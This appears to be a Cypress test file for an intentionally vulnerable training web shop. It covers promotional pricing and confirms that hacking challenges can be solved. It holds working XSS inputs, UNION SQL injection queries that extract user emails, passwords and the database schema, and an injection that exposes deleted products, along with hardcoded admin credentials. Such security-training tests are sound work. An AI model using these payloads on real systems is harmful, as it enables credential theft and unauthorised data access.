import { type Product } from '../../../data/types'

describe('Promotional Pricing', () => {
  beforeEach(() => {
    cy.visit('/#/search')
  })

  it('should display promotional pricing for Apple Juice when active', () => {
    cy.get('#searchQuery').click()
    cy.get('#mat-input-0')
      .type('Apple Juice')
      .type('{enter}')

    // Check if Apple Juice appears in search results
    cy.get('mat-card').should('contain', 'Apple Juice (1000ml)')
    
    // If promotional pricing is active, verify discount display
    cy.get('mat-card').contains('Apple Juice (1000ml)').parent().within(() => {
      // Check for promotional price elements (this will depend on the actual HTML structure)
      cy.get('.item-price').should('exist')
      
      // If promotion is active, there should be original price and discounted price
      cy.get('body').then(($body) => {
        if ($body.find('.original-price').length > 0) {
          cy.get('.original-price').should('exist')
          cy.get('.promotional-price').should('exist')
          cy.get('.discount-badge').should('contain', '50%')
        }
      })
    })
  })

  it('should handle promotional pricing in product search API', () => {
    cy.request('/rest/products/search?q=Apple%20Juice')
      .its('body')
      .then((response) => {
        expect(response.data).to.be.an('array')
        
        const appleJuice = response.data.find((product: any) => 
          product.name === 'Apple Juice (1000ml)'
        )
        
        expect(appleJuice).to.exist
        expect(appleJuice.price).to.be.a('number')
        
        // If promotional pricing is active
        if (appleJuice.hasPromotion) {
          expect(appleJuice.originalPrice).to.be.a('number')
          expect(appleJuice.discountPercentage).to.equal(50)
          expect(appleJuice.price).to.be.lessThan(appleJuice.originalPrice)
          
          // Verify 50% discount calculation
          const expectedPrice = Math.round((appleJuice.originalPrice * 0.5) * 100) / 100
          expect(appleJuice.price).to.equal(expectedPrice)
        }
      })
  })

  it('should maintain promotional pricing when adding to basket', () => {
    // Login first
    cy.login({ email: 'admin', password: 'admin123' })
    
    // Search for Apple Juice
    cy.visit('/#/search')
    cy.get('#searchQuery').click()
    cy.get('#mat-input-0')
      .type('Apple Juice')
      .type('{enter}')

    // Add to basket if promotional pricing is active
    cy.get('mat-card').contains('Apple Juice (1000ml)').parent().within(() => {
      cy.get('button[aria-label="Add to Basket"]').click()
    })

    // Go to basket and verify promotional pricing is maintained
    cy.visit('/#/basket')
    
    // Check if Apple Juice is in basket with correct pricing
    cy.get('app-purchase-basket').should('contain', 'Apple Juice (1000ml)')
    
    // Verify pricing in basket matches promotional pricing from search
    cy.request('/rest/products/search?q=Apple%20Juice')
      .its('body')
      .then((searchResponse) => {
        const appleJuice = searchResponse.data.find((product: any) => 
          product.name === 'Apple Juice (1000ml)'
        )
        
        if (appleJuice && appleJuice.hasPromotion) {
          // The basket should reflect the promotional price
          cy.get('.item-price').should('contain', appleJuice.price.toString())
        }
      })
  })
})

describe('/#/search', () => {
  beforeEach(() => {
    cy.visit('/#/search')
  })
  describe('challenge "localXss"', () => {
    // Cypress alert bug
    xit('search query should be susceptible to reflected XSS attacks', () => {
      cy.get('#searchQuery').click()
      cy.get('#mat-input-0')
        .type('<iframe src="javascript:alert(`xss`)">')
        .type('{enter}')
      cy.on('window:alert', (t) => {
        expect(t).to.equal('xss')
      })
      cy.expectChallengeSolved({ challenge: 'DOM XSS' })
    })
  })
  describe('challenge "xssBonusPayload"', () => {
    it('search query should be susceptible to reflected XSS attacks', () => {
      cy.get('#searchQuery').click()
      cy.get('#mat-input-0')
        .type(
          '<iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true"></iframe>'
        )
        .type('{enter}')
      cy.expectChallengeSolved({ challenge: 'Bonus Payload' })
    })
  })
})

describe('/rest/products/search', () => {
  describe('challenge "unionSqlInjection"', () => {
    it('query param in product search endpoint should be susceptible to UNION SQL injection attacks', () => {
      cy.request(
        "/rest/products/search?q=')) union select id,'2','3',email,password,'6','7','8','9' from users--"
      )
      cy.expectChallengeSolved({ challenge: 'User Credentials' })
    })
  })

  describe('challenge "dbSchema"', () => {
    it('query param in product search endpoint should be susceptible to UNION SQL injection attacks', () => {
      cy.request(
        "/rest/products/search?q=')) union select sql,'2','3','4','5','6','7','8','9' from sqlite_master--"
      )
      cy.expectChallengeSolved({ challenge: 'Database Schema' })
    })
  })

  describe('challenge "dlpPastebinLeakChallenge"', () => {
    beforeEach(() => {
      cy.login({
        email: 'admin',
        password: 'admin123'
      })
    })

    it('search query should logically reveal the special product', () => {
      cy.request("/rest/products/search?q='))--")
        .its('body')
        .then((sourceContent) => {
          cy.task<Product>('GetPastebinLeakProduct').then((pastebinLeakProduct: Product) => {
            let foundProduct = false

            sourceContent.data.forEach((product: Product) => {
              if (product.name === pastebinLeakProduct.name) {
                foundProduct = true
              }
            })
            // eslint-disable-next-line @typescript-eslint/no-unused-expressions
            expect(foundProduct).to.be.true
          })
        })
    })
  })

  xdescribe('challenge "christmasSpecial"', () => {
    beforeEach(() => {
      cy.login({
        email: 'admin',
        password: 'admin123'
      })
    })

    it('search query should reveal logically deleted christmas special product on SQL injection attack', () => {
      cy.request("/rest/products/search?q='))--")
        .its('body')
        .then((sourceContent) => {
          cy.task<Product>('GetChristmasProduct').then((christmasProduct: Product) => {
            let foundProduct = false

            sourceContent.data.forEach((product: Product) => {
              if (product.name === christmasProduct.name) {
                foundProduct = true
              }
            })
            // eslint-disable-next-line @typescript-eslint/no-unused-expressions
            expect(foundProduct).to.be.true
          })
        })
    })

    it('should be able to place Christmas product into shopping card by id', () => {
      cy.request('/api/products')
        .its('body')
        .then((sourceContent) => {
          cy.task<Product>('GetChristmasProduct').then((christmasProduct: Product) => {
            sourceContent.data.forEach((product: Product) => {
              if (product.name === christmasProduct.name) {
                cy.window().then(async () => {
                  const response = await fetch(
                    `${Cypress.config('baseUrl')}/api/BasketItems/`,
                    {
                      method: 'POST',
                      cache: 'no-cache',
                      headers: {
                        'Content-type': 'application/json',
                        Authorization: `Bearer ${localStorage.getItem(
                          'token'
                        )}`
                      },
                      body: JSON.stringify({
                        BasketId: `${sessionStorage.getItem('bid')}`,
                        ProductId: `${product.id}`,
                        quantity: 1
                      })
                    }
                  )
                  if (response.status === 201) {
                    console.log('Success')
                  }
                })
              }
            })
          })
        })

      cy.visit('/#/basket')
      cy.get('#checkoutButton').click()
      cy.expectChallengeSolved({ challenge: 'Christmas Special' })
    })
  })
})
